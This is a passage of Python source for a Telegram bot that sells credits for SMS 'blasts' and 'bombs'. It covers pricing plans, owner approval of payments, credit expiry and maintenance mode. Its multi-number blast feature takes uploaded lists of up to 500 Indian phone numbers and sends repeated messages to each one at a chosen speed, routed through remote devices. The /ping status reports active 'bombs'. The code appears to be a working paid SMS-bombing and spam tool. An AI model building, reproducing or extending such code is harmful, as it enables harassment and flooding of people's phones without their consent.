        lines.append(f"\n⭐ <b>{bf('STANDARD PLANS')}</b>")
        lines.append(SEP_THIN)
        for p in std_plans:
            pid    = p.get("id","")
            name   = p.get("name","Plan")
            price  = p.get("price","?")
            amount = p.get("credits",0)
            desc   = p.get("description","")
            lines.append(
                f"{em(EMOJI_STAR,'⭐')} <b>{name}</b>\n"
                f"   {em(EMOJI_COIN,'💰')} ᴄʀᴇᴅɪᴛs : <b>{amount}</b>\n"
                f"   {em(EMOJI_MONEY,'💵')} ᴘʀɪᴄᴇ   : <b>₹{price}</b>"
                + (f"\n   <i>{desc}</i>" if desc else "")
            )
            rows.append([btn(
                f"⭐ ʙᴜʏ {sc(str(name)[:18])} — ₹{price}",
                f"pricing:buy:{pid}",
                EMOJI_STAR, "⭐", "primary"
            )])

    if prem_plans:
        lines.append(f"\n{SEP}")
        lines.append(f"💎 <b>{bf('PREMIUM PLANS')}</b>")
        lines.append(SEP_THIN)
        for p in prem_plans:
            pid    = p.get("id","")
            name   = p.get("name","Plan")
            price  = p.get("price","?")
            amount = p.get("credits",0)
            desc   = p.get("description","")
            lines.append(
                f"{em(EMOJI_DIAMOND,'💎')} <b>{name}</b>\n"
                f"   {em(EMOJI_COIN,'💰')} ᴄʀᴇᴅɪᴛs : <b>{amount}</b>\n"
                f"   {em(EMOJI_MONEY,'💵')} ᴘʀɪᴄᴇ   : <b>₹{price}</b>\n"
                f"   {em(EMOJI_LIGHTNING,'⚡')} ᴘʀᴇᴍɪᴜᴍ sᴜᴘᴘᴏʀᴛ + ʙᴏɴᴜs"
                + (f"\n   <i>{desc}</i>" if desc else "")
            )
            rows.append([btn(
                f"💎 ʙᴜʏ {sc(str(name)[:16])} — ₹{price}",
                f"pricing:buy:{pid}",
                EMOJI_DIAMOND, "💎", "success"
            )])

    lines.append(f"\n{SEP_THIN}\n<i>💬 ᴘᴀʏᴍᴇɴᴛ ᴋᴇ ʙᴀᴀᴅ ᴏᴡɴᴇʀ ᴋᴏ screenshot ʙʜᴇᴊᴏ.</i>")
    rows.append([btn_url(f"💬 ᴄᴏɴᴛᴀᴄᴛ ᴏᴡɴᴇʀ", SUPER_ADMIN_LINK, EMOJI_CROWN, "👑", "primary")])
    rows.append([btn("🔙 ʙᴀᴄᴋ","user:home",EMOJI_GEAR,"🔙","primary")])

    await safe_edit(cq.message, Q("\n".join(lines)),
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows),
                    parse_mode="HTML")

@R.callback_query(F.data.startswith("pricing:buy:"))
async def pricing_buy_plan(cq: CallbackQuery):
    uid = cq.from_user.id; d = load()
    if not can_use(uid, d):
        await cq.answer("❌", show_alert=True); return
    pid   = cq.data.split(":")[-1]
    plans = d.get("pricing", {}).get("plans", [])
    plan  = next((p for p in plans if str(p.get("id","")) == pid), None)
    if not plan:
        await cq.answer("❌ Plan not found!", show_alert=True); return

    name    = plan.get("name","Plan")
    price   = plan.get("price","?")
    amount  = plan.get("credits",0)
    pay_info= plan.get("payment_info", f"ᴘᴀʏ ᴋᴀʀᴏ ᴀᴜʀ {SUPER_ADMIN_NAME} ᴋᴏ screenshot ʙʜᴇᴊᴏ.")
    tier    = plan.get("tier","standard")
    uname   = d.get("users",{}).get(str(uid),{}).get("name","User")
    tier_icon = "💎 ᴘʀᴇᴍɪᴜᴍ" if tier == "premium" else "⭐ ꜱᴛᴀɴᴅᴀʀᴅ"

    body = Q(
        f"{em(EMOJI_MONEY,'💳')} <b>{bf(f'BUY — {name}')}</b>\n{SEP_THIN}\n"
        f"{'💎' if tier=='premium' else '⭐'} ᴛɪᴇʀ      : <b>{tier_icon}</b>\n"
        f"{em(EMOJI_COIN,'💰')} ᴄʀᴇᴅɪᴛs  : <b>{amount}</b>\n"
        f"{em(EMOJI_MONEY,'💵')} ᴘʀɪᴄᴇ    : <b>₹{price}</b>\n"
        f"{SEP_THIN}\n"
        f"<b>ᴘᴀʏᴍᴇɴᴛ ɪɴsᴛʀᴜᴄsɪᴏɴs:</b>\n{pay_info}\n"
        f"{SEP_THIN}\n"
        f"ᴘᴀʏ ᴋᴀʀᴏ ᴀᴜʀ ᴏᴡɴᴇʀ ᴋᴏ ʏᴇ ʙʜᴇᴊᴏ:\n"
        f"<code>UID: {uid}\nName: {uname}\nPlan: {name}\nTier: {tier}\nAmount: ₹{price}</code>"
    )
    # notify owner
    for owner_uid in d.get("owners", []):
        try:
            await cq.bot.send_message(
                owner_uid,
                Q(f"{em(EMOJI_MONEY,'💰')} <b>{bf('PAYMENT REQUEST')}</b>\n{SEP_THIN}\n"
                  f"👤 {uname} (<code>{uid}</code>)\n"
                  f"💳 Plan: <b>{name}</b>\n"
                  f"💵 Price: <b>{price}</b>\n"
                  f"💰 Credits: <b>{amount}</b>"),
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
                    btn(f"✅ ᴀᴘᴘʀᴏᴠᴇ +{amount}",
                        f"owner:pay:approve:{uid}:{amount}",
                        EMOJI_CHECK,"✅","success"),
                    btn("❌ ʀᴇᴊᴇᴄᴛ",
                        f"owner:pay:reject:{uid}",
                        EMOJI_CROSS,"❌","danger"),
                ]]),
                parse_mode="HTML"
            )
        except Exception:
            pass
    await safe_edit(cq.message, body,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("🔙 ᴘʟᴀɴs","user:pricing",EMOJI_GEAR,"🔙","primary")]
        ]), parse_mode="HTML")
    await cq.answer("✅ Request owner ko bhej diya!", show_alert=True)

@R.callback_query(F.data.startswith("owner:pay:approve:"))
async def owner_pay_approve(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    parts  = cq.data.split(":")
    target = int(parts[3]); amount = int(parts[4])
    def _add(d):
        d.setdefault("users",{}).setdefault(str(target),{})
        d["users"][str(target)]["credits"] = \
            d["users"][str(target)].get("credits",0) + amount
        log_activity(d,"pay_approve",cq.from_user.id,
                     f"uid={target} +{amount}")
    atomic_update(_add)
    await cq.answer(f"✅ +{amount} credits added to {target}!", show_alert=True)
    try:
        await cq.bot.send_message(target,
            Q(f"{em(EMOJI_COIN,'💰')} <b>{bf('PAYMENT APPROVED')}</b>\n{SEP_THIN}\n"
              f"✅ <b>+{amount}</b> ᴄʀᴇᴅɪᴛs ᴀᴘᴋᴇ ᴀᴋᴀᴜɴᴛ ᴍᴇɪɴ ᴀᴅᴅ ʜᴏ ɢᴀʏᴇ! 🎉"),
            parse_mode="HTML")
    except Exception: pass
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CHECK,'✅')} ᴘᴀʏᴍᴇɴᴛ ᴀᴘᴘʀᴏᴠᴇᴅ — <code>{target}</code> +<b>{amount}</b>"),
        parse_mode="HTML")

@R.callback_query(F.data.startswith("owner:pay:reject:"))
async def owner_pay_reject(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌ Owner only!", show_alert=True); return
    target = int(cq.data.split(":")[-1])
    try:
        await cq.bot.send_message(target,
            Q(f"{em(EMOJI_CROSS,'❌')} <b>{bf('PAYMENT REJECTED')}</b>\n{SEP_THIN}\n"
              f"ᴀᴘᴋᴀ ᴘᴀʏᴍᴇɴᴛ ʀᴇᴊᴇᴄᴛ ʜᴏ ɢᴀʏᴀ. ᴅᴏʙᴀʀᴀ ᴋᴏsʜɪsʜ ᴋᴀʀᴏ."),
            parse_mode="HTML")
    except Exception: pass
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CROSS,'❌')} ᴘᴀʏᴍᴇɴᴛ ʀᴇᴊᴇᴄᴛᴇᴅ — <code>{target}</code>"),
        parse_mode="HTML")
    await cq.answer("❌ Rejected.", show_alert=True)

# ══════════════════════════════════════════════════════════════════
# FEATURE 8 — CREDIT EXPIRY SYSTEM
# ══════════════════════════════════════════════════════════════════
async def _credit_expiry_loop(bot: Bot):
    """
    Background loop — runs every hour.
    Checks all users for expired trial/temporary credits
    and zeroes them out, notifying the user.
    """
    log.info("[EXPIRY] Credit expiry checker started")
    while True:
        await asyncio.sleep(3600)
        try:
            d   = load()
            now = int(time.time())
            expired_uids = []
            for uid_str, udata in d.get("users", {}).items():
                exp = udata.get("credits_expire_at", 0)
                if exp and now >= exp and udata.get("credits", 0) > 0:
                    expired_uids.append(uid_str)

            if not expired_uids:
                continue

            def _zero(d):
                for uid_str in expired_uids:
                    udata = d.get("users", {}).get(uid_str, {})
                    udata["credits"] = 0
                    udata["credits_expire_at"] = 0
                    log_activity(d, "credits_expired", int(uid_str), "auto-expired")
            atomic_update(_zero)

            for uid_str in expired_uids:
                try:
                    await bot.send_message(
                        int(uid_str),
                        Q(f"{em(EMOJI_WARNING,'⚠️')} <b>{bf('CREDITS EXPIRED')}</b>\n"
                          f"{SEP_THIN}\nᴀᴘᴋᴇ ᴛʀᴀʏᴀʟ ᴄʀᴇᴅɪᴛs ᴇxᴘᴀɪʀ ʜᴏ ɢᴀʏᴇ.\n"
                          f"ɴᴀʏᴇ ᴄʀᴇᴅɪᴛs ᴋᴇ ʟɪʏᴇ /start ᴅᴀʙᴀᴏ."),
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
            log.info(f"[EXPIRY] Zeroed credits for {len(expired_uids)} users")
        except Exception as e:
            log.error(f"[EXPIRY] Loop error: {e}")

# Owner: add credits with expiry (trial)
@R.callback_query(F.data.startswith("owner:credits:trial:"))
async def owner_credits_trial(cq: CallbackQuery):
    """Add trial credits that expire after N hours."""
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌", show_alert=True); return
    parts  = cq.data.split(":")
    # format: owner:credits:trial:uid:amount:hours
    if len(parts) < 6:
        await cq.answer("❌ Bad format", show_alert=True); return
    target = int(parts[3]); amount = int(parts[4]); hours = int(parts[5])
    exp_at = int(time.time()) + hours * 3600
    def _add(d):
        u = d.setdefault("users", {}).setdefault(str(target), {})
        u["credits"]           = u.get("credits", 0) + amount
        u["credits_expire_at"] = exp_at
        log_activity(d, "trial_credits", cq.from_user.id,
                     f"uid={target} +{amount} expires={hours}h")
    atomic_update(_add)
    await cq.answer(f"✅ +{amount} trial credits ({hours}h) added!", show_alert=True)
    try:
        await cq.bot.send_message(target,
            Q(f"{em(EMOJI_GIFT,'🎁')} <b>{bf('TRIAL CREDITS ADDED')}</b>\n{SEP_THIN}\n"
              f"✅ <b>+{amount}</b> ᴄʀᴇᴅɪᴛs (<b>{hours}h</b> ᴛʀᴀʏᴀʟ)\n"
              f"⏳ ᴇxᴘɪʀᴇs: <b>{fmt_time(exp_at)}</b>"),
            parse_mode="HTML")
    except Exception: pass

# User: check credit expiry status
@R.callback_query(F.data == "user:credits")
async def user_credits_view(cq: CallbackQuery):
    uid = cq.from_user.id; d = load()
    if not can_use(uid, d):
        await cq.answer("❌", show_alert=True); return
    udata  = d.get("users", {}).get(str(uid), {})
    creds  = udata.get("credits", 0)
    exp_at = udata.get("credits_expire_at", 0)
    uses   = udata.get("uses", 0)
    refs   = udata.get("referrals", 0)
    exp_line = ""
    if exp_at:
        now = int(time.time())
        if now < exp_at:
            remaining = exp_at - now
            h = remaining // 3600; m = (remaining % 3600) // 60
            exp_line = f"\n{em(EMOJI_WARNING,'⏳')} ᴇxᴘɪʀᴇs ɪɴ: <b>{h}h {m}m</b>"
        else:
            exp_line = f"\n{em(EMOJI_CROSS,'❌')} ᴄʀᴇᴅɪᴛs ᴇxᴘɪʀᴇᴅ!"

    body = Q(
        f"{em(EMOJI_COIN,'💰')} <b>{bf('MY CREDITS')}</b>\n{SEP_THIN}\n"
        f"{em(EMOJI_COIN,'💰')} ʙᴀʟᴀɴᴄᴇ   : <b>{creds}</b>\n"
        f"{em(EMOJI_ROCKET,'📤')} ᴛᴏᴛᴀʟ ᴜsᴇs : <b>{uses}</b>\n"
        f"{em(EMOJI_USERS,'👥')} ʀᴇғᴇʀʀᴀʟs  : <b>{refs}</b>"
        f"{exp_line}"
    )
    await safe_edit(cq.message, body,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("💳 ʙᴜʏ ᴄʀᴇᴅɪᴛs","user:pricing",   EMOJI_MONEY,  "💳","success"),
             btn("🎁 ʀᴇᴅᴇᴇᴍ",      "user:redeem",    EMOJI_GIFT,   "🎁","primary")],
            [btn("👥 ʀᴇғᴇʀ & ᴇᴀʀɴ","user:refer",     EMOJI_USERS,  "👥","primary"),
             btn("💸 ᴛʀᴀɴsғᴇʀ",    "user:transfer",  EMOJI_MONEY,  "💸","primary")],
            [btn("🔙 ʙᴀᴄᴋ",         "user:home",      EMOJI_GEAR,   "🔙","primary")],
        ]), parse_mode="HTML")


# ══════════════════════════════════════════════════════════════════
# v4.1 HIGH-IMPACT FEATURES — Multi, Templates, Maintenance, Ping,
# Search, Paginated History, Leaderboard, Contacts, Daily Report
# ══════════════════════════════════════════════════════════════════

def is_maintenance(d: dict) -> bool:
    return bool(d.get("maintenance", {}).get("enabled", False))

def maintenance_text(d: dict) -> str:
    msg = d.get("maintenance", {}).get("message", "🛠 Bot under maintenance.")
    return Q(f"{em(EMOJI_WARNING,'🛠')} <b>{bf('MAINTENANCE')}</b>\n{SEP_THIN}\n{msg}")

async def check_access_or_maint(uid: int, d: dict) -> tuple:
    """Returns (ok, reply_text_or_None). Owner/admin always ok."""
    if is_owner(uid, d) or is_admin(uid, d):
        return True, None
    if is_banned(uid, d):
        return False, Q(f"{em(EMOJI_CROSS,'🚫')} ʙᴀɴ ʜᴏ ɢᴀʏᴇ ʜᴏ.")
    if is_maintenance(d):
        return False, maintenance_text(d)
    if not can_use(uid, d):
        return False, Q(f"{em(EMOJI_CROSS,'⛔')} ɴᴏ ᴀᴄᴄᴇss")
    return True, None

# ── /ping ────────────────────────────────────────────────────────
@R.message(Command("ping"))
async def cmd_ping(msg: Message):
    t0 = time.time()
    d = load()
    uid = msg.from_user.id
    if not (is_owner(uid, d) or is_admin(uid, d)):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ᴀᴅᴍɪɴ/ᴏᴡɴᴇʀ ᴏɴʟʏ"), parse_mode="HTML")
        return
    latency = round((time.time() - t0) * 1000)
    uptime_s = int(time.time() - BOT_START_TIME)
    h, rem = divmod(uptime_s, 3600)
    m, s = divmod(rem, 60)
    active = len([x for x in USER_SESSIONS.values() if x.task and not x.task.done()])
    bombs = sum(1 for x in _BOMB_SESSIONS.values() if x.task and not x.task.done())
    devices = len(get_cached_devices())
    db_ok = "✅" if os.path.exists(_DATA_FILE) else "❌"
    maint = "🔴 ON" if is_maintenance(d) else "🟢 OFF"
    body = (
        f"{em(EMOJI_ROCKET,'🏓')} <b>{bf('PONG')}</b> — {_VERSION}\n"
        f"{SEP_THIN}\n"
        f"⏱ ʟᴀᴛᴇɴᴄʏ   : <b>{latency} ms</b>\n"
        f"⏳ ᴜᴘᴛɪᴍᴇ    : <b>{h}h {m}m {s}s</b>\n"
        f"💾 ᴅʙ        : {db_ok}\n"
        f"📡 ᴅᴇᴠɪᴄᴇs  : <b>{devices}</b>\n"
        f"🚀 ᴀᴄᴛɪᴠᴇ   : <b>{active}</b> blasts / <b>{bombs}</b> bombs\n"
        f"🛠 ᴍᴀɪɴᴛ    : {maint}\n"
        f"{SEP_THIN}\n"
        f"<i>{datetime.now().strftime('%d/%m/%Y %H:%M:%S')}</i>"
    )
    await msg.answer(Q(body), parse_mode="HTML")

# ── Maintenance Mode ─────────────────────────────────────────────
@R.callback_query(F.data == "owner:maintenance")
async def owner_maintenance_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("❌ Owner only!", show_alert=True); return
    on = is_maintenance(d)
    msg = d.get("maintenance", {}).get("message", "")
    body = Q(
        f"{em(EMOJI_WARNING,'🛠')} <b>{bf('MAINTENANCE MODE')}</b>\n{SEP_THIN}\n"
        f"sᴛᴀᴛᴜs : <b>{'🔴 ON' if on else '🟢 OFF'}</b>\n"
        f"ᴍsɢ    : <i>{msg[:120]}</i>"
    )
    rows = [
        [btn("🟢 ᴛᴜʀɴ ᴏғғ" if on else "🔴 ᴛᴜʀɴ ᴏɴ",
             "owner:maint:toggle", EMOJI_WARNING, "🛠", "danger" if not on else "success")],
        [btn("📝 sᴇᴛ ᴍsɢ", "owner:maint:msg", EMOJI_ROCKET, "📝", "primary")],
        [btn("🔙 ʙᴀᴄᴋ", "owner:tab:3", EMOJI_GEAR, "🔙", "primary")],
    ]
    await safe_edit(cq.message, body, reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "owner:maint:toggle")
async def owner_maint_toggle(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌", show_alert=True); return
    def _tog(d):
        m = d.setdefault("maintenance", {"enabled": False, "message": "🛠 Bot under maintenance."})
        m["enabled"] = not m.get("enabled", False)
        return m["enabled"]
    on = atomic_update(_tog)
    await cq.answer(f"{'🔴 Maintenance ON' if on else '🟢 Maintenance OFF'}", show_alert=True)
    d = load()
    await owner_maintenance_menu(cq, None)

@R.callback_query(F.data == "owner:maint:msg")
async def owner_maint_msg_start(cq: CallbackQuery, state: FSMContext):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌", show_alert=True); return
    await state.set_state(S.maintenance_msg)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_ROCKET,'📝')} <b>{bf('SET MAINTENANCE MESSAGE')}</b>\n{SEP_THIN}\nNaya message bhejo:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","owner:maintenance",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.message(S.maintenance_msg)
async def owner_maint_msg_recv(msg: Message, state: FSMContext):
    if not is_owner(msg.from_user.id, load()):
        await state.clear(); return
    text = (msg.text or "").strip()
    await state.clear()
    if not text:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} ᴋʜᴀʟɪ ɴᴀʜɪɴ"), parse_mode="HTML"); return
    def _set(d):
        d.setdefault("maintenance", {})["message"] = text
    atomic_update(_set)
    await msg.answer(Q(f"{em(EMOJI_CHECK,'✅')} ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ ᴍsɢ ᴜᴘᴅᴀᴛᴇᴅ"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ʙᴀᴄᴋ","owner:maintenance",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

# ── Multi-Number Blast (CSV) ─────────────────────────────────────
@R.callback_query(F.data == "multi:home")
async def multi_home(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    uid = cq.from_user.id; d = load()
    ok, deny = await check_access_or_maint(uid, d)
    if not ok:
        await cq.answer("❌", show_alert=True)
        try: await safe_edit(cq.message, deny, parse_mode="HTML")
        except: pass
        return
    body = Q(
        f"{em(EMOJI_ROCKET,'📋')} <b>{bf('MULTI-NUMBER BLAST')}</b>\n{SEP_THIN}\n"
        f"CSV / TXT file upload karo — ek line pe ek number.\n"
        f"<i>Format: 9876543210  ya  +919876543210</i>\n"
        f"{SEP_THIN}\n"
        f"{em(EMOJI_COIN,'💰')} ᴄʀᴇᴅɪᴛs: <b>{get_user_credits(uid, d)}</b>"
    )
    await safe_edit(cq.message, body,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("📁 ᴜᴘʟᴏᴀᴅ ғɪʟᴇ", "multi:upload", EMOJI_CHECK, "📁", "success")],
            [btn("🔙 ʙᴀᴄᴋ", "user:home", EMOJI_GEAR, "🔙", "primary")],
        ]), parse_mode="HTML")

@R.callback_query(F.data == "multi:upload")
async def multi_upload_start(cq: CallbackQuery, state: FSMContext):
    await state.set_state(S.multi_csv_upload)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_ROCKET,'📁')} <b>{bf('UPLOAD NUMBERS FILE')}</b>\n{SEP_THIN}\n"
          f".txt ya .csv bhejo (max 500 numbers)."),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","multi:home",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.message(S.multi_csv_upload, F.document)
async def multi_csv_recv(msg: Message, state: FSMContext):
    uid = msg.from_user.id; d = load()
    ok, deny = await check_access_or_maint(uid, d)
    if not ok:
        await state.clear()
        await msg.answer(deny, parse_mode="HTML"); return
    doc = msg.document
    if not doc or (doc.file_size or 0) > 200_000:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} File too large (max 200KB)"), parse_mode="HTML"); return
    try:
        file = await msg.bot.get_file(doc.file_id)
        buf = io.BytesIO()
        await msg.bot.download_file(file.file_path, buf)
        raw = buf.getvalue().decode("utf-8", errors="ignore")
    except Exception as e:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Download failed: {e}"), parse_mode="HTML"); return
    numbers = []
    for line in raw.splitlines():
        line = line.strip().replace(",", " ").replace(";", " ")
        for part in line.split():
            digits = re.sub(r"\D", "", part)
            if digits.startswith("91") and len(digits) == 12:
                digits = digits[2:]
            if len(digits) == 10 and digits[0] in "6789":
                numbers.append(digits)
    numbers = list(dict.fromkeys(numbers))[:500]
    if not numbers:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Koi valid 10-digit Indian number nahi mila."), parse_mode="HTML"); return
    await state.update_data(multi_nums=numbers)
    await state.set_state(S.multi_message)
    await msg.answer(
        Q(f"{em(EMOJI_CHECK,'✅')} <b>{len(numbers)}</b> numbers loaded.\n{SEP_THIN}\n"
          f"Ab SMS message bhejo (ya template pick karo):"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("📝 ᴛᴇᴍᴘʟᴀᴛᴇs", "tpl:pick_multi", EMOJI_STAR, "📝", "primary")],
            [btn("🔙 ᴄᴀɴᴄᴇʟ", "multi:home", EMOJI_GEAR, "🔙", "primary")],
        ]), parse_mode="HTML")

@R.message(S.multi_csv_upload)
async def multi_csv_not_doc(msg: Message, state: FSMContext):
    await msg.answer(Q(f"{em(EMOJI_WARNING,'⚠️')} Document (txt/csv) bhejo."), parse_mode="HTML")

@R.message(S.multi_message)
async def multi_got_message(msg: Message, state: FSMContext):
    text = (msg.text or "").strip()
    if not text:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Message empty!"), parse_mode="HTML"); return
    await state.update_data(multi_msg=text)
    await state.set_state(S.multi_speed)
    await msg.answer(
        Q(f"{em(EMOJI_ROCKET,'⚡')} <b>{bf('SELECT SPEED')}</b>"),
        reply_markup=speed_kb("multi"), parse_mode="HTML")

@R.callback_query(F.data.startswith("multi:speed:"))
async def multi_speed_cb(cq: CallbackQuery, state: FSMContext):
    speed = cq.data.split(":")[-1]
    await state.update_data(multi_speed=speed)
    await state.set_state(S.multi_count)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_STAR,'📊')} Har number pe kitne SMS?\n<i>Example: 5</i>"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","multi:home",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.message(S.multi_count)
async def multi_got_count(msg: Message, state: FSMContext):
    uid = msg.from_user.id; d = load()
    try:
        count = max(1, min(int(msg.text.strip()), 50 if is_owner(uid, d) else 10))
    except:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Valid number bhejo."), parse_mode="HTML"); return
    data = await state.get_data()
    numbers = data.get("multi_nums", [])
    message = data.get("multi_msg", "")
    speed = data.get("multi_speed", "medium")
    await state.clear()
    total_needed = len(numbers) * count
    credits = get_user_credits(uid, d)
    if not is_admin(uid, d) and credits < total_needed:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Insufficient credits! Need {total_needed}, have {credits}"), parse_mode="HTML"); return
    devices = get_cached_devices()
    if not devices:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} No devices online!"), parse_mode="HTML"); return
    # deduct credits upfront for non-admin
    if not is_admin(uid, d):
        def _ded(d):
            return deduct_credits(uid, total_needed, d)
        if not atomic_update(_ded):
            await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Credit deduct failed"), parse_mode="HTML"); return
    pm = await msg.answer(
        Q(f"{em(EMOJI_ROCKET,'🚀')} <b>{bf('MULTI BLAST STARTED')}</b>\n{SEP_THIN}\n"
          f"📱 ɴᴜᴍʙᴇʀs : <b>{len(numbers)}</b>\n"
          f"📤 ᴘᴇʀ ɴᴜᴍ  : <b>{count}</b>\n"
          f"📊 ᴛᴏᴛᴀʟ   : <b>{total_needed}</b>\n"
          f"⚡ sᴘᴇᴇᴅ   : <b>{speed}</b>"),
        reply_markup=stop_send_kb(), parse_mode="HTML")
    speed_map = {"fast": SPEED_FAST, "medium": SPEED_MEDIUM, "slow": SPEED_SLOW}
    delay = speed_map.get(speed, SPEED_DEFAULT)
    session = UserSession(uid)
    session.number = f"MULTI:{len(numbers)}"
    session.blast_data = {"numbers": numbers, "message": message, "count": count}
    USER_SESSIONS[uid] = session

    async def _multi_loop():
        sent = failed = 0
        try:
            for num in numbers:
                if session.cancelled:
                    break
                for _ in range(count):
                    if session.cancelled:
                        break
                    dev = random.choice(devices) if devices else None
                    ok_send = False
                    if dev:
                        sims = dev.get("sims") or [0]
                        sim = sims[0] if isinstance(sims[0], int) else 0
                        ok_send = await send_sms_via_device(dev["fb_url"], dev["dev_id"], sim, num, message)
                    if ok_send:
                        sent += 1
                        session.sent += 1
                    else:
                        failed += 1
                        session.failed += 1
                    if (sent + failed) % 5 == 0:
                        try:
                            await pm.edit_text(
                                progress_text(sent, failed, total_needed, get_user_credits(uid, load()), speed.upper()),
                                parse_mode="HTML", reply_markup=stop_send_kb())
                        except: pass
                    await asyncio.sleep(delay)
        finally:
            USER_SESSIONS.pop(uid, None)
            def _stats(d):
                d["stats"]["total_sent"] = d["stats"].get("total_sent", 0) + sent
                d["stats"]["total_failed"] = d["stats"].get("total_failed", 0) + failed
                u = d["users"].setdefault(str(uid), {})
                u["uses"] = u.get("uses", 0) + sent
                hist = d.setdefault("sms_history", {}).setdefault(str(uid), [])
                hist.append({"timestamp": int(time.time()), "number": f"MULTI:{len(numbers)}",
                             "message": message[:40], "status": "stopped" if session.cancelled else "sent",
                             "sent": sent, "failed": failed})
                if len(hist) > 100:
                    d["sms_history"][str(uid)] = hist[-100:]
            atomic_update(_stats)
            try:
                await pm.edit_text(
                    Q(f"{em(EMOJI_CHECK,'✅')} <b>{bf('MULTI BLAST DONE')}</b>\n{SEP_THIN}\n"
                      f"✅ sᴇɴᴛ   : <b>{sent}</b>\n❌ ғᴀɪʟᴇᴅ : <b>{failed}</b>\n"
                      f"📱 ɴᴜᴍʙᴇʀs: <b>{len(numbers)}</b>"),
                    parse_mode="HTML",
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
                        btn("📋 ᴀɢᴀɪɴ","multi:home",EMOJI_ROCKET,"📋","success"),
                        btn("🏠 ʜᴏᴍᴇ","user:home",EMOJI_GEAR,"🏠","primary")
                    ]]))
            except: pass

    session.task = asyncio.create_task(_multi_loop())
    asyncio.create_task(send_channel_log(msg.bot,
        Q(f"📋 <b>MULTI BLAST</b> | uid:<code>{uid}</code> | nums:{len(numbers)} | count:{count}")))

# ── SMS Template Library ─────────────────────────────────────────
@R.callback_query(F.data == "tpl:owner")
async def tpl_owner_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("❌ Owner only!", show_alert=True); return
    tpls = d.get("sms_templates", [])
    lines = [f"{em(EMOJI_STAR,'📝')} <b>{bf('SMS TEMPLATES')}</b>\n{SEP_THIN}\nTotal: <b>{len(tpls)}</b>\n"]
    for i, t in enumerate(tpls[:15]):
        lines.append(f"{i+1}. <b>{t.get('name','?')}</b> — <i>{t.get('body','')[:40]}...</i>")
    rows = [[btn("➕ ᴀᴅᴅ", "tpl:add", EMOJI_CHECK, "➕", "success")]]
    for i, t in enumerate(tpls[:10]):
        rows.append([btn(f"🗑 {t.get('name','?')[:20]}", f"tpl:del:{i}", EMOJI_CROSS, "🗑", "danger")])
    rows.append([btn("🔙 ʙᴀᴄᴋ", "owner:tab:1", EMOJI_GEAR, "🔙", "primary")])
    await safe_edit(cq.message, Q("\n".join(lines)),
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "tpl:add")
async def tpl_add_start(cq: CallbackQuery, state: FSMContext):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌", show_alert=True); return
    await state.set_state(S.template_add_name)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_STAR,'📝')} <b>{bf('NEW TEMPLATE')}</b>\n{SEP_THIN}\nTemplate name bhejo:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","tpl:owner",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.message(S.template_add_name)
async def tpl_name_recv(msg: Message, state: FSMContext):
    name = (msg.text or "").strip()[:40]
    if not name:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Name required"), parse_mode="HTML"); return
    await state.update_data(tpl_name=name)
    await state.set_state(S.template_add_body)
    await msg.answer(Q(f"{em(EMOJI_STAR,'📝')} Ab template body (SMS text) bhejo:"), parse_mode="HTML")

@R.message(S.template_add_body)
async def tpl_body_recv(msg: Message, state: FSMContext):
    body = (msg.text or "").strip()
    data = await state.get_data()
    name = data.get("tpl_name", "Template")
    await state.clear()
    if not body:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Body empty"), parse_mode="HTML"); return
    def _add(d):
